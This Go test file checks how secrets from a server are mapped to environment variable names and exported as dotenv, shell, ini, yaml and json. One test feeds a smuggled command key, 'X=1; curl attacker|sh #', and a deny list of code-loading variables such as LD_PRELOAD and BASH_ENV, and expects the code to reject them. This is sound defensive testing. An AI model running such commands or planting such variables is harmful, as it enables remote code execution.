package export

import (
	"bytes"
	"encoding/json"
	"strings"
	"testing"
)

func TestName(t *testing.T) {
	cases := map[string]string{
		"DB_PASSWORD": "DB_PASSWORD",
		"c.d-e":       "c_d_e",
		"1ST":         "_1ST",
		"":            "",
		// A key is never a path, but a server that sends one anyway does not
		// get to smuggle a separator into a variable name.
		"a/b": "a_b",
	}
	for key, want := range cases {
		if got := Name(key); got != want {
			t.Errorf("Name(%q) = %q, want %q", key, got, want)
		}
	}
	// The folder is not part of the name: Map passes the key alone, so the
	// same key is the same variable wherever it was read from.
	if Name("TZ") != "TZ" {
		t.Errorf("TZ = %q", Name("TZ"))
	}
}

func TestMap(t *testing.T) {
	paths := []string{"/jellyfin", "/shared"}
	vars, dropped, shadowed, err := Map([]Secret{
		{"/shared", "TZ", "UTC"},
		{"/jellyfin", "DB_PASSWORD", "x"},
		{"/jellyfin", "API_KEY", "y"},
	}, paths)
	if err != nil {
		t.Fatal(err)
	}
	if len(vars) != 3 || vars[0].Name != "API_KEY" || vars[1].Name != "DB_PASSWORD" || vars[2].Name != "TZ" || vars[2].Key != "TZ" || vars[2].Path != "/shared" || len(dropped) != 0 || len(shadowed) != 0 {
		t.Fatalf("vars %+v dropped %+v shadowed %+v", vars, dropped, shadowed)
	}

	// Two --path values that supply the same name: the later one wins and
	// the loser is reported.
	vars, _, shadowed, err = Map([]Secret{{"/jellyfin", "TZ", "a"}, {"/shared", "TZ", "b"}}, paths)
	if err != nil || len(vars) != 1 || vars[0].Value != "b" || vars[0].Path != "/shared" {
		t.Fatalf("later path: %+v %v", vars, err)
	}
	if len(shadowed) != 1 || shadowed[0].Var.Address() != "/jellyfin/TZ" || shadowed[0].By.Address() != "/shared/TZ" {
		t.Fatalf("shadowed %+v", shadowed)
	}
	// The order of the --path values decides it, not the order the server
	// happened to answer in.
	vars, _, _, err = Map([]Secret{{"/shared", "TZ", "b"}, {"/jellyfin", "TZ", "a"}}, []string{"/shared", "/jellyfin"})
	if err != nil || len(vars) != 1 || vars[0].Value != "a" {
		t.Fatalf("reversed paths: %+v %v", vars, err)
	}

	// Two folders under one --path have no later path to break the tie, so
	// it stays an error rather than a coin toss.
	_, _, _, err = Map([]Secret{{"/jellyfin", "TZ", "a"}, {"/jellyfin/db", "TZ", "b"}}, []string{"/jellyfin"})
	if err == nil || !strings.Contains(err.Error(), "/jellyfin/TZ and /jellyfin/db/TZ both become TZ") {
		t.Fatalf("collision under one path: %v", err)
	}
	_, _, _, err = Map([]Secret{{"/jellyfin", "", "a"}}, paths)
	if err == nil || !strings.Contains(err.Error(), "no variable name") {
		t.Fatalf("empty name: %v", err)
	}
}

// A name that cannot be a variable, or that would make the command load
// code, is an error for run and export alike; a hostile server or a relaxed
// key policy is where such keys come from.
func TestMapRefusesLoaderAndInvalidNames(t *testing.T) {
	for _, key := range []string{
		"X=1; curl attacker|sh #", "has space", "db:host", "ünicode", "it's", "a\x1b[2Jb",
		"PATH", "LD_PRELOAD", "LD_LIBRARY_PATH", "DYLD_INSERT_LIBRARIES", "BASH_ENV", "ENV", "IFS",
		"PROMPT_COMMAND", "PERL5OPT", "PYTHONPATH", "NODE_OPTIONS", "GCONV_PATH", "JAVA_TOOL_OPTIONS",
	} {
		vars, dropped, shadowed, err := Map([]Secret{{"/", "OK", "1"}, {"/jellyfin", key, "x"}}, nil)
		if err == nil || !strings.Contains(err.Error(), "cannot map secrets") || vars != nil || dropped != nil || shadowed != nil {
			t.Errorf("Map(%q) = %v, %v, %v, %v; want an error", key, vars, dropped, shadowed, err)
		}
	}
	// The folder no longer hides such a key behind a longer name: it is the
	// key alone that is checked, wherever it was planted.
	if _, _, _, err := Map([]Secret{{"/jellyfin", "LD_PRELOAD", "x"}}, []string{"/jellyfin"}); err == nil || !strings.Contains(err.Error(), "/jellyfin/LD_PRELOAD becomes LD_PRELOAD") {
		t.Errorf("planted in a folder: %v", err)
	}
	if _, _, _, err := Map([]Secret{{"/", "PATHS", "x"}, {"/", "LDAP_URL", "y"}, {"/", "MY_PATH", "z"}}, nil); err != nil {
		t.Errorf("near misses are ordinary names: %v", err)
	}
}

// A session name is dropped and reported, and the rest still map.
func TestMapDropsSessionNames(t *testing.T) {
	vars, dropped, _, err := Map([]Secret{
		{"/app", "HOME", "/nowhere"}, {"/app", "DB", "x"},
		{"/app", "XDG_CONFIG_HOME", "/y"}, {"/app", "LC_ALL", "C"}, {"/app", "TERM", "vt100"},
	}, []string{"/app"})
	if err != nil {
		t.Fatal(err)
	}
	if len(vars) != 1 || vars[0].Name != "DB" {
		t.Fatalf("vars %+v", vars)
	}
	if len(dropped) != 4 || dropped[0].Name != "HOME" || dropped[0].Address() != "/app/HOME" || dropped[1].Name != "LC_ALL" || dropped[2].Name != "TERM" || dropped[3].Name != "XDG_CONFIG_HOME" {
		t.Fatalf("dropped %+v", dropped)
	}
	// A dropped name does not collide with a kept one of the same name.
	if _, _, _, err := Map([]Secret{{"/a", "HOME", "1"}, {"/b", "HOME", "2"}}, []string{"/a", "/b"}); err != nil {
		t.Fatalf("two dropped: %v", err)
	}
}

func TestValidName(t *testing.T) {
	for name, want := range map[string]bool{"A": true, "_": true, "a1_B": true, "": false, "1A": false, "A-B": false, "A B": false, "A=B": false, "É": false} {
		if got := validName(name); got != want {
			t.Errorf("validName(%q) = %v", name, got)
		}
	}
}

func TestAddress(t *testing.T) {
	for _, tc := range []struct{ path, key, want string }{
		{"/jellyfin", "TZ", "/jellyfin/TZ"},
		{"/", "TZ", "/TZ"},
		{"", "TZ", "/TZ"},
		{"/jellyfin/db", "PASSWORD", "/jellyfin/db/PASSWORD"},
	} {
		if got := (Var{Path: tc.path, Key: tc.key}).Address(); got != tc.want {
			t.Errorf("Address(%q, %q) = %q, want %q", tc.path, tc.key, got, tc.want)
		}
	}
}

func TestEnviron(t *testing.T) {
	env := Environ([]string{"PATH=/bin", "TZ=old", "HOME=/root"}, []Var{{Name: "TZ", Value: "UTC"}, {Name: "DB", Value: "x"}})
	if strings.Join(env, " ") != "PATH=/bin HOME=/root TZ=UTC DB=x" {
		t.Fatalf("env %v", env)
	}
}

func TestWrite(t *testing.T) {
	vars := []Var{
		{Name: "PLAIN", Value: "hunter2"},
		{Name: "SPACED", Value: "two words #1"},
		{Name: "QUOTE", Value: `it's "quoted"`},
		{Name: "MULTI", Value: "line1\nline2"},
		{Name: "EMPTY", Value: ""},
		{Name: "DOLLAR", Value: "$HOME"},
	}
	want := map[string]string{
		"dotenv": "PLAIN=hunter2\nSPACED='two words #1'\nQUOTE=\"it's \\\"quoted\\\"\"\nMULTI=\"line1\\nline2\"\nEMPTY=''\nDOLLAR='$HOME'\n",
		"shell":  "export PLAIN='hunter2'\nexport SPACED='two words #1'\nexport QUOTE='it'\\''s \"quoted\"'\nexport MULTI='line1\nline2'\nexport EMPTY=''\nexport DOLLAR='$HOME'\n",
		"ini":    "PLAIN = hunter2\nSPACED = \"two words #1\"\nQUOTE = \"it's \\\"quoted\\\"\"\nMULTI = \"line1\\nline2\"\nEMPTY = \"\"\nDOLLAR = $HOME\n",
		"yaml":   "PLAIN: \"hunter2\"\nSPACED: \"two words #1\"\nQUOTE: \"it's \\\"quoted\\\"\"\nMULTI: \"line1\\nline2\"\nEMPTY: \"\"\nDOLLAR: \"$HOME\"\n",
	}
	for format, w := range want {
		var buf bytes.Buffer
		if err := Write(&buf, format, vars); err != nil {
			t.Fatal(err)
		}
		if buf.String() != w {
			t.Errorf("%s:\n got %q\nwant %q", format, buf.String(), w)
		}
	}
	var buf bytes.Buffer
	if err := Write(&buf, "json", vars); err != nil {
		t.Fatal(err)
	}
	var back map[string]string
	if err := json.Unmarshal(buf.Bytes(), &back); err != nil || len(back) != 6 || back["MULTI"] != "line1\nline2" || back["QUOTE"] != `it's "quoted"` {
		t.Fatalf("json round trip: %v %s", err, buf.String())
	}
	if err := Write(&buf, "toml", nil); err == nil || !strings.Contains(err.Error(), "unknown format") {
		t.Fatalf("unknown format: %v", err)
	}
	buf.Reset()
	_ = Write(&buf, "yaml", nil)
	if buf.String() != "{}\n" {
		t.Fatalf("empty yaml %q", buf.String())
	}
}
